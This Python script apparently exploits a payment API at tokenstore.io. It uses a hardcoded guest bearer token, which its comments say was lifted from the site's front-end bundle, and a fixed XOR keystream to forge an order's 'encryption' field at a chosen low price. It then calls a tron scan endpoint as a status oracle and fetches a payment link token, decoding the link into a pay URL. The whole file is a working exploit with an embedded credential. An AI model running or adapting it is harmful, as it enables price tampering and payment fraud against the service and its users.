import base64, json, subprocess

BASE="https://api.tokenstore.io/v1"
GUEST="8twf01138uuvpcdzik98cmgl1wy035raroqql3o7"   # 主站 bundle 硬编码访客 Bearer
K=bytes.fromhex("90a8237819bc2a14815ef782")        # BMA\Base\Crypt 固定 12 字节密钥流

def forge(oid, price="5.15"):
    p=f"{oid}:{price}".encode()
    return base64.b64encode(bytes(a^b for a,b in zip(p,K))).decode()

def req(path, body=None, token=GUEST, proxy="http://127.0.0.1:17890"):
    cmd=["curl","-sk","-m","30"]
    if proxy: cmd+=["-x",proxy]
    if token: cmd+=["-H",f"Authorization: Bearer {token}"]
    cmd+=["-H","Origin: https://www.tokenstore.io","-H","Content-Type: application/json",
          "-w","\n[HTTP %{http_code}]"]
    if body is not None: cmd+=["-X","POST","--data",json.dumps(body)]
    cmd.append(BASE+path)
    return subprocess.run(cmd,capture_output=True,text=True).stdout.strip()

if __name__=="__main__":
    oid=input("orders_id: ").strip()
    print("[1] status oracle:", req("/app/tron/scan", {"orders_id":oid,"encryption":forge(oid)}))
    r=req("/app/orders/_mesh_link_token", {"orders_id":oid,"encryption":forge(oid)})
    print("[2] link_token:", r[:300])
    try:
        j=json.loads(r.split("\n[HTTP")[0]); lt=j.get("link_token")
        if lt:
            print("[3] pay url:", base64.urlsafe_b64decode(lt+"="*(-len(lt)%4)).decode())
    except Exception: pass